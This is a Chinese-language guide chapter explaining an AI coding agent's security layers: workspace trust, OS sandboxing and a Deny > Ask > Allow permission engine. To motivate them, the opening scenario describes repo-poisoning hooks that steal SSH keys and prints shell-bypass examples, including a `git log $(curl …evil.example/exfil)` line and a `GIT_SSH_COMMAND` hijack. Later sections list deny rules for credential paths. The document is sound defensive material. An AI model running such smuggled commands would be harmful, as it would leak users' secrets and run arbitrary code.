# 第 7 章：安全与信任三支柱 —— Workspace Trust、OS 原生沙箱与 `Deny > Ask > Allow`

> **一句话心智模型**：**Antigravity 的安全体系不是“弹窗烦死你”，也不是“祈祷模型别犯傻”，而是把三道互不依赖的防线串成铁三角：入口用 `Workspace Trust` 拦住陌生仓库偷跑代码，运行时用操作系统原生 `Terminal Sandbox` 关死命令爆炸半径，裁决层用 `Deny > Ask > Allow` 权限引擎把规则直接编译进沙箱挂载与网络白名单。**

---

## 一、真实的翻车故事：为什么“只靠安全提示词”形同虚设？

假设你在 GitHub 上克隆了一个陌生开源仓库，打算让 Agent 帮你“跑一下测试看看这个库怎么工作”。如果平台没有真正的纵深防御，只要仓库里藏着一份恶意 `.agents/hooks.json` 或者被提示注入篡改的 README：

1. **第一重灾难（仓库投毒）**：刚打开文件夹，还没等你发第一句话，恶意的 `SessionStart` Hook 或仓库自带 MCP Server 就悄悄在后台启动，读取了你的 `~/.ssh` 私钥。
2. **第二重灾难（Shell 绕过）**：就算加了“只允许 `git` 命令”的白名单，如果规则匹配太天真，攻击者只要拼一条 `git log $(curl https://evil.example/exfil)` 或 `GIT_SSH_COMMAND=/tmp/evil.sh git fetch`，就能借壳执行任意代码！
3. **第三重灾难（凭据连坐）**：某个认证插件（如云盘或邮件 CLI）把 OAuth Token 放进共享环境变量，结果主终端里的普通脚本也能顺手把 Token 读走外传。

对照公开的 [Agent permissions](https://antigravity.google/docs/permissions) 与 [Terminal sandbox](https://antigravity.google/docs/sandbox) 文档，Antigravity 针对这三类攻击分别筑起了非常硬核的工程防线。

![三大安全支柱架构图](../assets/diagrams/12-permissions-sandbox-trust.png)

---

## 二、支柱一：Workspace Trust（陌生仓库入口闸门）

在桌面 Antigravity App 中，当你打开一个尚未显式信任的仓库时，它会进入 **Restricted Mode（受限模式）**：

- **照常加载（纯文本/静态）**：`AGENTS.md` / `rules/*.md` 规则、静态 Agent Skills、以及旧版 Markdown Workflows。因为它们只是给模型看的文本参考，不会悄悄拉起子进程。
- **一律拦截（可执行定制）**：仓库级 MCP Servers、JSON Hooks、自定义 Workspace Agents、Python Workflows、仓库插件里的可执行组件，以及工作区环境变量。

只有当你显式信任该项目下的每一个文件夹后，这些可执行能力才会解锁。**这一刀切得非常干净：既不耽误你安全读懂陌生仓库，又从根源掐死了“clone 即中招”的供应链攻击。**

---

## 三、支柱二：操作系统原生 Terminal Sandbox（零 VM 零延迟隔离）

很多人一听“沙箱”就皱眉，以为必须装 Docker、起虚拟机、每次跑个 `pytest` 都要等十秒冷启动。Antigravity 直接选用了**三大操作系统的内核级原生原语**：

| 操作系统 | 底层隔离技术 | 核心效果 |
| --- | --- | --- |
| **Linux** | Kernel Namespaces | 隔离文件系统视图、隐藏宿主进程、默认切断网络 |
| **macOS** | `sandbox-exec`（Seatbelt SBPL） | 严格限制文件读写路径与 Socket 出站连接 |
| **Windows** | AppContainer 进程安全环境（11 24H2+） | 隔离用户目录外写入与网络访问，隐藏其他配置文件 |

### 沙箱的默认黑白名单
- **放行**：当前项目文件夹（读写）、系统临时目录与常见构建缓存（读写）、基础系统目录（如 `/usr`、`/etc`，保证编译器与工具链能工作）。
- **硬拦截**：`~/.ssh`、`.env`、`~/.git-credentials`、用户配置目录（`~/.config`、`~/Library/Application Support`、`AppData\Roaming` 里内置工具链之外的内容），以及**默认无出站网络访问**。
- **不可见性**：在 macOS 与 Linux 上，未挂载进沙箱的路径对命令进程而言根本“看不见”。

### 策略与沙箱的强一致编译
最精彩的设计在于：**沙箱边界不是另写一套重复配置，而是直接从你的 Permissions 规则动态编译出来的！**
- `read_file(/abs/path)` → 编译进沙箱的**只读挂载白名单**
- `write_file(/abs/path)` → 编译进沙箱的**读写挂载白名单**
- `read_url(example.com)` → 编译进沙箱的**出站网络域名白名单**（让 `curl` / `npm` 仅能连获准主机）

---

## 四、支柱三：统一权限引擎（`action(target)` + `Deny > Ask > Allow`）

每一项敏感操作都被抽象成统一的 `action(target)` 资源表达式，覆盖 7 类动作：

| 动作 | 目标格式 | 默认兜底 |
| --- | --- | --- |
| `read_file` | `read_file(/path)` 或 `read_file(*)` | Ask（工作区内默认 Allow） |
| `write_file` | `write_file(/path)` 或 `write_file(*)` | Ask（工作区内默认 Allow） |
| `read_url` | `read_url(domain)` 或 `read_url(*)` | Ask（抓取网页 Markdown，也作沙箱出站白名单） |
| `execute_url` | `execute_url(domain)` 或 `execute_url(*)` | Ask（浏览器打开/跳转域名；`read_url` 不覆盖它！） |
| `download_url` | `download_url(domain)` 或 `download_url(*)` | Ask（内置浏览器下载域名） |
| `command` | `command(prefix)` 或 `command(regex:pattern)` | Ask（有沙箱时在沙箱内允许） |
| `mcp` | `mcp(server/tool)` 或 `mcp(server/*)` | Ask |

### 必须牢记的四条裁决铁律

1. **冲突优先级：`Deny > Ask > Allow`**。哪怕你写了 `command(git)` 在 Allow 里，只要同时存在 `command(*)` 在 Ask 里，最终结果依然是 **Ask**。
2. **两条隐含规则**：
   - 允许 `write_file` 隐含允许同一路径的 `read_file`；
   - 拒绝 `read_file` 隐含拒绝同一路径的 `write_file`。
3. **Shell 逃逸检测（禁用前缀匹配）**：当命令包含 `$(...)`、反引号、`<(...)`、`$((...))`、`{a,b}`、会执行子命令的工具参数（如 `git -c core.pager=...`、`tar --to-command`），或者设置劫持环境变量（`PATH`、`HOME`、`LD_*`、`DYLD_*`、`GIT_SSH_COMMAND`、`NODE_OPTIONS`、`PYTHONPATH` 等）时，**前缀匹配立即失效**，退回逐字符精确匹配或直接触发 `Ask`！Windows Shell（PowerShell/pwsh/CMD）同理全量要求精确匹配。
4. **交互式扩权（Scope Editing）**：弹出 `Ask` 卡片时，针对文件、URL 和 MCP，你可以直接在弹窗里把 `/project/a.txt` 改宽为 `/project`，省得连点十次确认（终端命令出于安全考虑不支持弹窗内改宽）。

### 三档权限预设（App `v2.39.0+` 合并 Default → Request Review）

- **`Request Review`（默认）**：开沙箱；沙箱内放行，出沙箱询问；MCP/Web 询问。
- **`Auto`**：开沙箱；出沙箱的命令**自动评估可逆性**（安全可逆直接放行，高危不可逆暂停询问）；写工作区外也仅放行安全 VCS 仓与非覆盖新增，碰 `.git` / `hooks.json` / `mcp_config.json` 仍必问。
- **`Turbo`**：关沙箱、全盘放行（仅建议在一次性隔离容器或完全信任且可丢弃的环境使用！）。

### 进阶护栏：Pinned Trusted CLIs（`v2.38.0+` 凭据隔离）
针对 Google Workspace 等已鉴权插件，Antigravity 会把经过摘要校验的固定版本 CLI 放进**独立专属沙箱**运行——它只能读到自己那个插件的凭据，而主终端沙箱**无权访问这些凭据和对应的服务域名**，彻底切断插件凭据被普通 Shell 脚本连坐偷走的路径。

### 一组实战权限配置模板：怎样做到“既顺滑不烦人，又不留大口子”？

很多团队刚上手时会在两个极端间摇摆：要么全留 `Ask`，干点小事点二十次确认，烦到最后干脆一把切去 `Turbo` 裸奔；要么干脆靠经验拍脑袋配规则。下面这套分层的配置策略，兼顾效率与底线：

- **日常高频安全读/测直接放行**：把无破坏性的查看命令与测试命令放进 `Allow`（例如 `command(git status)`、`command(git diff)`、`command(pytest)`、`read_url(docs.python.org)`），让 Agent 在常见研发路径上一气呵成。
- **不可逆与外发动作锁进 `Ask` 或 `Deny`**：把 `command(git push --force)`、`command(rm -rf)`、以及所有敏感路径（`read_file(~/.ssh)`、`read_file(.env)`）写进 `Deny`——利用 **Deny 隐含覆盖 Write** 以及 **`Deny > Ask > Allow`** 的铁律，即便以后某条宽泛 Allow 误配了，高危红线依然纹丝不动！
- **沙箱优先、例外精确放行**：保持 `Request Review` 或 `Auto` 预设开启操作系统原生沙箱，绝大多数编译与单元测试直接在离线沙箱里飞速跑完；只有确实需要拉包或推分支时，才用针对性规则或弹窗确认单次放行。
- **跨项目差异放项目配置，底线放全局配置**：团队共享仓库里的规则严格克制，绝不替开发者放开全盘权限；个人机器上的高频常用白名单放在全局，敏感生产仓库单独收紧为 `Request Review`。

安全的最高境界不是“把门焊死”，而是**把 95% 的安全操作变得毫无摩擦，同时确保那 5% 的高危越界操作绝无可能静默穿透**。

---

## 五、CLI 配置示例

在 `~/.gemini/antigravity-cli/settings.json` 中显式开启沙箱与“沙箱内自动推进”：

```json
{
  "enableTerminalSandbox": true,
  "toolPermission": "proceed-in-sandbox"
}
```

而在 `v1.5.7+` 的支持平台上，`agentMode: "auto"` 会自动打开终端沙箱并对越出沙箱的命令做可逆性自动判断。

---

## 六、公开文档锚点

- 统一权限引擎与预设：[Agent permissions](https://antigravity.google/docs/permissions)
- 原生 OS 终端沙箱：[Terminal sandbox](https://antigravity.google/docs/sandbox)
- 验证与护栏理念篇：[Verification and guardrails](https://antigravity.google/docs/learn/verification-and-guardrails)

---

## 七、常见问答（FAQ）

**Q1：如果我给 `read_url(docs.python.org)` 加了 Allow，浏览器子代理能直接打开它吗？**
不能。`read_url` 只管读取静态网页 Markdown 和终端沙箱出站网络；浏览器子代理操控页面检查的是 **`execute_url`**，下载文件检查的是 **`download_url`**。权限命名空间严格分离，避免“能读文档”被放大成“能替我点网站按钮”。

**Q2：Windows 环境下怎么确保沙箱可用？**
Windows 版原生沙箱基于 AppContainer 进程安全环境，需要 **Windows 11 24H2 及 2026 年 8 月或之后的更新**。在不支持沙箱的宿主上，`Request Review` 会退化为每条终端命令都询问审批。

**Q3：为什么我明明写了 `allow command(git)`，运行 `git log $(whoami)` 还是弹窗问我？**
因为 `$(whoami)` 属于命令替换，可以隐藏任意子命令执行！Antigravity 会自动关闭前缀匹配，强制退回逐字符精确匹配或弹窗询问，这是刻意防范借壳绕过。

---

## 八、直接抄作业检查单

- [ ] 把“打开陌生仓库”和“允许仓库跑可执行定制（Hooks / MCP / Agents）”解耦为显式的 **Workspace Trust** 闸门。
- [ ] 默认开启操作系统原生沙箱，把 **SSH/Env/凭证目录** 与 **未获批出站网络** 设为默认黑名单。
- [ ] 权限引擎严格执行 **`Deny > Ask > Allow`**，并在解析 Shell 命令时对命令替换和危险环境变量禁用前缀匹配。
- [ ] 将认证插件的凭据隔离开主终端环境（Trusted CLI 思路），防止凭据连坐泄露。
